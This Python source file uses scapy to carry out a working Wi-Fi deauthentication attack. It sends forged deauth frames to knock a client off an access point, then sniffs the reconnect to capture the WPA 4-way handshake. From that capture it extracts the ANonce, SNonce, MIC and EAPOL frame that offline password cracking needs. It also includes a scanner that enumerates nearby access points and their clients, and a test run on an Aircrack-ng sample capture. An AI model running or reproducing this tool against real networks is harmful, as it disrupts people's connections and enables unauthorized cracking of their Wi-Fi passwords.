import time
import threading
from scapy.all import rdpcap, sendp, sniff, Dot11,RadioTap, Dot11, Dot11Deauth,Dot11Beacon,EAPOL


class deauthentication:
    def __init__(self):
        self.stop_deauthentication = False

    def get_cyper_msg(self,mac_ap, mac_client,iface):
        t1 = threading.Thread(target=self.start_deauthentication, args=(mac_ap, iface, mac_client), daemon=True)
        t1.start()
        return self.sniff_cyper_msg(mac_ap, iface, mac_client,t1)

    def start_deauthentication(self,mac_ap, iface, mac_client="ff:ff:ff:ff:ff:ff", packet_count=5, interval=0.1):
        pkt_ap_to_client = (RadioTap() /Dot11(type=0, subtype=12, addr1=mac_client, addr2=mac_ap, addr3=mac_ap) /Dot11Deauth(reason=7))
        pkt_client_to_ap = (RadioTap() /Dot11(type=0, subtype=12, addr1=mac_ap, addr2=mac_client, addr3=mac_ap) /Dot11Deauth(reason=7))

        for i in range(1, packet_count + 1):
            if self.stop_deauthentication:
                break
            sendp(pkt_ap_to_client, iface=iface, count=1, verbose=False)
            sendp(pkt_client_to_ap, iface=iface, count=1, verbose=False)
            time.sleep(interval)


    def sniff_cyper_msg(self,mac_ap, iface, mac_client=None, deauth_thread=None):
        mac_ap = mac_ap.lower()
        target_client = mac_client.lower() if mac_client else None
        
        captured_packets = []
        beacon_captured = False
        eapol_count = 0

        def packet_handler(pkt):
            nonlocal beacon_captured, eapol_count, target_client

            if not pkt.haslayer(Dot11):
                return

            if not beacon_captured and pkt.haslayer(Dot11Beacon):
                if pkt.addr2 and pkt.addr2.lower() == mac_ap:
                    captured_packets.append(pkt)
                    beacon_captured = True
                    if deauth_thread and deauth_thread.is_alive():
                        self.stop_deauthentication = True
                    print(f"[+] Captured Beacon for AP: {mac_ap}")

            elif pkt.haslayer(EAPOL):
                addr1 = pkt.addr1.lower() if pkt.addr1 else ""
                addr2 = pkt.addr2.lower() if pkt.addr2 else ""
                
                if mac_ap not in (addr1, addr2):
                    return

                current_client = addr2 if addr1 == mac_ap else addr1

                if target_client is None:
                    target_client = current_client
                    print(f"[*] Locking capture onto client: {target_client}")

                if {addr1, addr2} == {mac_ap, target_client}:
                    captured_packets.append(pkt)
                    eapol_count += 1
                    print(f"[+] Captured EAPOL ({eapol_count}/4) | {addr2} -> {addr1}")
    
        def stop_filter(pkt):
            return beacon_captured and eapol_count >= 4
    
        print(f"[*] sniffing for handshake on AP {mac_ap} through interface {iface}...")
        print("[*] waiting for device to connect to network (press Ctrl+C to stop)...")

        try:
            sniff(iface=iface,prn=packet_handler,stop_filter=stop_filter,store=0)
        except KeyboardInterrupt:
            print("[*] Capture stopped")
        return self.extract_handshake_data(captured_packets)


    def extract_handshake_data(self, packets,with_ssid=True):
        handshake_info = {
            "ssid": None,
            "ap_mac": None,
            "client_mac": None,
            "anonce": None,      
            "snonce": None,      
            "mic": None,         
            "eapol_frame": None  
        }

        if with_ssid:
            for pkt in packets:
                if pkt.haslayer(Dot11Beacon):
                    try:
                        handshake_info["ssid"] = (
                            pkt.info.decode("utf-8", errors="ignore")
                            or "<UKNOWEN>"
                        )
                    except Exception:
                        handshake_info["ssid"] = "<UKNOWEN>"
                    break

        eapol_packets = [pkt for pkt in packets if pkt.haslayer(EAPOL)]
        print(f"EAPOL packets found: {len(eapol_packets)}")

        if len(eapol_packets) < 2:
            raise ValueError("Not enough EAPOL packets captured to extract handshake data.")

        for pkt in eapol_packets:
            if not pkt.haslayer(Dot11):
                continue
            raw_eapol = bytes(pkt[EAPOL])
            
            if len(raw_eapol) < 99:
                continue

            print(len(raw_eapol))
            print(raw_eapol[5:7].hex())
            key_info = int.from_bytes(raw_eapol[5:7], byteorder="big")
            
            
            has_ack = bool(key_info & 0x0080)
            has_mic = bool(key_info & 0x0100)
            print(f"len={len(raw_eapol)}",f"ack={has_ack}",f"mic={has_mic}")
            if has_ack and not has_mic:
                handshake_info["ap_mac"] = pkt[Dot11].addr2
                handshake_info["client_mac"] = pkt[Dot11].addr1
                print(f"AP MAC: {handshake_info['ap_mac']}, Client MAC: {handshake_info['client_mac']}")
                handshake_info["anonce"] = raw_eapol[17:49].hex()

            elif not has_ack and has_mic and handshake_info["snonce"] is None:
                handshake_info["snonce"] = raw_eapol[17:49].hex()
                handshake_info["mic"] = raw_eapol[81:97].hex()
                
                zeroed_eapol = raw_eapol[:81] + (b'\x00' * 16) + raw_eapol[97:]
                handshake_info["eapol_frame"] = zeroed_eapol.hex()
        print(handshake_info)
        return handshake_info



def get_macs(iface,scan_time=15):
    networks = {} 

    def packet_handler(pkt):
        if not pkt.haslayer(Dot11):
            return

        channel = None

        if pkt.haslayer(Dot11Beacon):
            stats = pkt[Dot11Beacon].network_stats()
            channel = stats.get("channel")        

        if pkt.type == 0 and pkt.subtype == 8:
            bssid = pkt.addr2
            ssid = pkt.info.decode('utf-8', errors='ignore') or "<UKNOWEN>"
            
            if bssid not in networks:
                networks[bssid] = {"ssid": ssid, "clients": set(), "channel": channel}
                print(f"net detected [AP]: {ssid} | BSSID: {bssid}")

        elif pkt.type == 2:
            ds_flags = pkt.FCfield & 0x3
            ap_mac = None
            client_mac = None

            if ds_flags == 1:    # To-DS=1, From-DS=0 
                ap_mac = pkt.addr1
                client_mac = pkt.addr2
            elif ds_flags == 2:  # To-DS=0, From-DS=1 
                client_mac = pkt.addr1
                ap_mac = pkt.addr2

            if ap_mac and client_mac and not client_mac.startswith(("ff:ff", "33:33", "01:00")):
                if ap_mac not in networks:
                    networks[ap_mac] = {"ssid": "<UKNOWEN>", "clients": set(), "channel": channel}
                
                if client_mac not in networks[ap_mac]["clients"]:
                    networks[ap_mac]["clients"].add(client_mac)
                    print(f"[Client]: {client_mac} connected to {ap_mac}")

    
    sniff(iface=iface, prn=packet_handler, store=0, timeout=scan_time)
    return networks


if __name__ == "__main__":
    packets = rdpcap("networks\\attacks\\Aircrack-ng\\shipin.cap")

    d = deauthentication()

    result = d.extract_handshake_data(packets,with_ssid=True)

    print("\n=== RESULT ===")
    print(result)

    required = [
        "ssid",
        "ap_mac",
        "client_mac",
        "anonce",
        "snonce",
        "mic",
        "eapol_frame"]

    for field in required:
        if result.get(field) is None:
            print(f"FAILED -> {field}")
        else:
            print(f"OK -> {field}")

   
